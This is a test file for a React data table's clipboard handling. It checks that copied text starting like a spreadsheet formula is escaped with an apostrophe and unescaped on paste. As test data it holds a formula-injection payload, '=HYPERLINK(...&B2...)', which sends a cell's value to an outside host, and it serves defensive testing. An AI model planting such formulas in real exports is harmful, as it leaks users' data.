import { createRef } from "react";
import {
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
} from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeAll, describe, expect, it, vi } from "vitest";

import { loadFormulaEditor } from "../../../components/editors/use-formula-editor-preload";
import createTable from "../../../core/create-table";
import { DataTable } from "../../../index";
import { EDITING_LABELS } from "../../../labels/editing";
import { type DataTableApi } from "../../../types/api";
import { type DataTableColumn } from "../../../types/column";
import { type DataTableProps } from "../../../types/props";
import loadFormulaRuntime from "../../formulas/utils/load-formula-runtime";

beforeAll(async () => {
  await Promise.all([loadFormulaRuntime(), loadFormulaEditor()]);
});

type Person = { id: number; name: string; city: string };

const PEOPLE: ReadonlyArray<Person> = Array.from({ length: 6 }, (_, index) => ({
  id: index + 1,
  name: `name ${index + 1}`,
  city: `city ${index + 1}`,
}));

const COLUMNS = [{ field: "name" }, { field: "city" }];

afterEach(() => {
  cleanup();
  window.getSelection()?.removeAllRanges();
});

/** Marks the page text from one element to another, as a browser does on a Shift+click. */
function markText(from: Element, to: Element) {
  const range = document.createRange();
  range.setStartBefore(from);
  range.setEndAfter(to);
  const selection = window.getSelection();
  selection?.removeAllRanges();
  selection?.addRange(range);
}

describe("engine-8: Ctrl+C after a Shift+click over several rows", () => {
  it("drops the marked page text and copies the selected rows", async () => {
    const user = userEvent.setup();
    const apiRef = createRef<DataTableApi<Person>>();
    const onClipboardCopy = vi.fn<(text: string) => void>();
    render(
      <DataTable
        label="People"
        rows={PEOPLE}
        columns={COLUMNS}
        apiRef={apiRef}
        onClipboardCopy={onClipboardCopy}
      />,
    );
    const cell = (id: number) => {
      const element = apiRef.current?.getCellElement(id, "name") ?? null;
      if (element == null) throw new Error(`There is no cell of row ${id}.`);
      return element;
    };
    await user.click(cell(2));
    // jsdom marks no text on a Shift+click, so the test does what the browser does on the press.
    markText(cell(2), cell(6));
    expect(window.getSelection()?.toString()).not.toBe("");

    fireEvent.click(cell(6), { shiftKey: true, detail: 1 });
    expect(window.getSelection()?.toString()).toBe("");

    await user.keyboard("{Control>}c{/Control}");

    const rows = PEOPLE.slice(1).map(({ name, city }) => `${name}\t${city}`);
    expect(onClipboardCopy).toHaveBeenCalledWith(rows.join("\n"));
  });
});

function setupTable(props: Partial<DataTableProps>) {
  const onClipboardCopy = vi.fn<(text: string) => void>();
  const controller = createTable({
    label: "Values",
    rows: [],
    columns: [],
    cellSelection: true,
    onClipboardCopy,
    ...props,
  });
  controller.start();
  const { api } = controller.table;
  async function copy() {
    await api.copySelection();
    return onClipboardCopy.mock.lastCall?.[0] ?? "";
  }
  return { api, copy };
}

/** Copies one row with a value and the text `o`, as two cells or as a selected row. */
async function copyRow(
  value: unknown,
  column: Partial<DataTableColumn> = {},
  props: Partial<DataTableProps> = {},
) {
  const { api, copy } = setupTable({
    rows: [{ id: 1, value, other: "o" }],
    columns: [{ ...column, field: "value" }, { field: "other" }],
    ...props,
  });
  if (props.cellSelection === false) api.selectRow(1);
  else {
    api.selectCellRange({ id: 1, field: "value" }, { id: 1, field: "other" });
  }
  return copy();
}

const LINK = '=HYPERLINK("https://e/?d="&B2,"Open")';

const FORMULA_TEXTS = [LINK, "+63 912", "@romar", "-2+3", "\uFF1D1+1"];

describe("a copied text that starts like a formula", () => {
  it.each(FORMULA_TEXTS)("gets an apostrophe in a block: %s", async (value) => {
    await expect(copyRow(value)).resolves.toBe(`'${value}\to`);
  });

  it.each(FORMULA_TEXTS)(
    "gets an apostrophe in a selected row: %s",
    async (value) => {
      const text = copyRow(value, {}, { cellSelection: false });

      await expect(text).resolves.toBe(`'${value}\to`);
    },
  );

  it("gets the apostrophe inside its quotes", async () => {
    await expect(copyRow("=a\tb")).resolves.toBe(`"'=a\tb"\to`);
  });

  it("gets an apostrophe if the raw value is copied", async () => {
    const text = copyRow(
      "=1+1",
      {},
      { ignoreValueFormatterDuringExport: true },
    );

    await expect(text).resolves.toBe("'=1+1\to");
  });

  it("gets an apostrophe if a number shows it", async () => {
    const column: Partial<DataTableColumn> = {
      type: "number",
      valueFormatter: () => "=1+1",
    };

    await expect(copyRow(7, column)).resolves.toBe("'=1+1\to");
  });

  it("gets an apostrophe if it is the label of a numeric option", async () => {
    const label = '=HYPERLINK("http://x","y")';
    const column: Partial<DataTableColumn> = {
      type: "singleSelect",
      valueOptions: [{ value: 7, label }],
    };

    await expect(copyRow(7, column)).resolves.toBe(`'${label}\to`);
  });

  it.each<[number, string | null, string]>([
    [-5, null, "-5"],
    [-5, "-5 kg", "-5 kg"],
    [5, "+5%", "+5%"],
    [-1234.5, "-\u20b11,234.50", "-\u20b11,234.50"],
  ])("leaves the number %s shown as %s", async (value, shown, expected) => {
    const column: Partial<DataTableColumn> = { type: "number" };
    if (shown != null) column.valueFormatter = () => shown;

    await expect(copyRow(value, column)).resolves.toBe(`${expected}\to`);
  });

  it.each([-5, -1e-7])("leaves the raw number %s", async (value) => {
    const text = copyRow(
      value,
      { type: "number" },
      { ignoreValueFormatterDuringExport: true },
    );

    await expect(text).resolves.toBe(`${value}\to`);
  });

  it.each(["+63 912", "@romar"])(
    "stays exact in a copy of one cell: %s",
    async (value) => {
      const { api, copy } = setupTable({
        rows: [{ id: 1, value }],
        columns: [{ field: "value" }],
      });
      const cell = { id: 1, field: "value" };
      api.selectCellRange(cell, cell);

      await expect(copy()).resolves.toBe(value);
    },
  );

  it("checks a long shown number in a short time", async () => {
    const shown = `+${"1 ".repeat(50_000)}(`;
    const start = performance.now();

    const text = await copyRow(1, {
      type: "number",
      valueFormatter: () => shown,
    });

    expect(performance.now() - start).toBeLessThan(3000);
    expect(text).toBe(`'${shown}\to`);
  });
});

/** Pastes a text into the one cell of a table and returns the value of the cell. */
async function pasteCell(text: string) {
  const { api } = setupTable({
    rows: [{ id: 1, value: "" }],
    columns: [{ field: "value", editable: true }],
    cellSelection: false,
  });
  api.setCellFocus(1, "value");
  await api.pasteText(text);
  return api.getCellValue(1, "value");
}

describe("a paste of a text with an apostrophe", () => {
  it.each(["=1+1", "+63 912", "@romar", "-2+3"])(
    "takes the apostrophe before %s away",
    async (value) => {
      await expect(pasteCell(`'${value}`)).resolves.toBe(value);
    },
  );

  it.each([
    ["''=1", "'=1"],
    ["'''@romar", "''@romar"],
  ])("takes one apostrophe away from %s", async (text, expected) => {
    await expect(pasteCell(text)).resolves.toBe(expected);
  });

  it.each(["'hello", "'", "''a", "=1+1", "-5 kg"])(
    "keeps %s as it is",
    async (text) => {
      await expect(pasteCell(text)).resolves.toBe(text);
    },
  );

  it("takes it away in a new row too", async () => {
    const { api } = setupTable({
      rows: [{ id: 1, value: "" }],
      columns: [{ field: "value", editable: true }],
      cellSelection: false,
      clipboardPasteOptions: {
        createRows: () => [{ id: 2, value: "" }],
      },
    });
    api.setCellFocus(1, "value");

    await api.pasteText("a\n'@romar");

    expect(api.getCellValue(2, "value")).toBe("@romar");
  });

  it("keeps the values of a copy inside the table", async () => {
    const source = { a: "=a\tb", b: "+63 912", n: -5 };
    const { api, copy } = setupTable({
      rows: [
        { id: 1, ...source },
        { id: 2, a: "", b: "", n: 0 },
      ],
      columns: [
        { field: "a", editable: true },
        { field: "b", editable: true },
        { field: "n", type: "number", editable: true },
      ],
    });
    api.selectCellRange({ id: 1, field: "a" }, { id: 1, field: "n" });
    const text = await copy();
    expect(text).toBe(`"'=a\tb"\t'+63 912\t-5`);
    api.selectCellRange({ id: 2, field: "a" }, { id: 2, field: "n" });

    await api.pasteText(text);

    expect(api.getRow(2)).toEqual({ id: 2, ...source });
  });
});

/**
 * Copies a text from the column `a` of row 1 and pastes it into row 2, as one cell or as a block of
 * the two columns.
 */
async function copyAndPaste(
  value: string,
  size: "one cell" | "a block",
  column: Partial<DataTableColumn> = {},
) {
  const { api, copy } = setupTable({
    rows: [
      { id: 1, a: value, b: "o" },
      { id: 2, a: "", b: "" },
    ],
    columns: [
      { ...column, field: "a", editable: true },
      { field: "b", editable: true },
    ],
  });
  const end = size === "one cell" ? "a" : "b";
  const select = (id: number) => {
    api.setCellFocus(id, "a");
    api.selectCellRange({ id, field: "a" }, { id, field: end });
  };
  select(1);
  const text = await copy();
  select(2);
  await api.pasteText(text);
  return { api, text };
}

const APOSTROPHE_TEXTS = ["'=1+1", "'@home", "'-5", "''=1+1"];

describe("a text with an apostrophe in a copy and paste inside the table", () => {
  it.each(APOSTROPHE_TEXTS)("stays exact in a block: %s", async (value) => {
    const { api, text } = await copyAndPaste(value, "a block");

    expect(text).toBe(`'${value}\to`);
    expect(api.getRow(2)).toEqual({ id: 2, a: value, b: "o" });
  });

  it.each(APOSTROPHE_TEXTS)("stays exact in one cell: %s", async (value) => {
    const { api, text } = await copyAndPaste(value, "one cell");

    expect(text).toBe(`'${value}`);
    expect(api.getCellValue(2, "a")).toBe(value);
  });

  it("gets one more apostrophe in a selected row", async () => {
    const text = copyRow("'=1+1", {}, { cellSelection: false });

    await expect(text).resolves.toBe("''=1+1\to");
  });

  it.each(["a block", "one cell"] as const)(
    "stays a literal text in a formula column: %s",
    async (size) => {
      const { api } = await copyAndPaste("'=1+1", size, {
        allowFormulas: true,
      });

      expect(api.getCellValue(2, "a")).toBe("'=1+1");
      expect(api.getFormulaResult(2, "a")).toBeNull();
    },
  );

  it.each(["'hello", "'", "''a"])(
    "gets no apostrophe without a formula start: %s",
    async (value) => {
      const block = await copyAndPaste(value, "a block");
      const one = await copyAndPaste(value, "one cell");

      expect(block.text).toBe(`${value}\to`);
      expect(block.api.getCellValue(2, "a")).toBe(value);
      expect(one.text).toBe(value);
      expect(one.api.getCellValue(2, "a")).toBe(value);
    },
  );

  it("adds none to a formula text in a copy of one cell", async () => {
    const { api, text } = await copyAndPaste("=1+1", "one cell");

    expect(text).toBe("=1+1");
    expect(api.getCellValue(2, "a")).toBe("=1+1");
  });
});

interface Entry {
  id: number;
  name: string;
  copy: string;
}

function renderEntries(props: Partial<DataTableProps<Entry>> = {}) {
  const user = userEvent.setup();
  const apiRef = createRef<DataTableApi<Entry>>();
  render(
    <DataTable
      label="Entries"
      rows={[{ id: 1, name: LINK, copy: "" }]}
      columns={[
        { field: "name", editable: true },
        { field: "copy", editable: true },
      ]}
      apiRef={apiRef}
      {...props}
    />,
  );
  function api() {
    const { current } = apiRef;
    if (current == null) throw new Error("The table gave no api.");
    return current;
  }
  function cell(field: string) {
    const element = api().getCellElement(1, field);
    if (element == null) throw new Error(`There is no cell of ${field}.`);
    return element;
  }
  return { user, api, cell };
}

describe("a text that starts like a formula, inside the table", () => {
  it("is filled into another cell without an apostrophe", async () => {
    const { user, api, cell } = renderEntries({ cellSelection: true });
    await user.click(cell("name"));

    await user.keyboard("{Control>}r{/Control}");

    await waitFor(() => expect(api().getCellValue(1, "copy")).toBe(LINK));
  });

  it("shows in the formula bar without an apostrophe", async () => {
    const { user, cell } = renderEntries({
      showFormulaBar: true,
      disableFormulaAutocomplete: true,
    });

    await user.click(cell("name"));

    const bar = await screen.findByLabelText<HTMLTextAreaElement>(
      EDITING_LABELS.formulaBar,
      { selector: "textarea" },
    );
    expect(bar.value).toBe(LINK);
  });
});
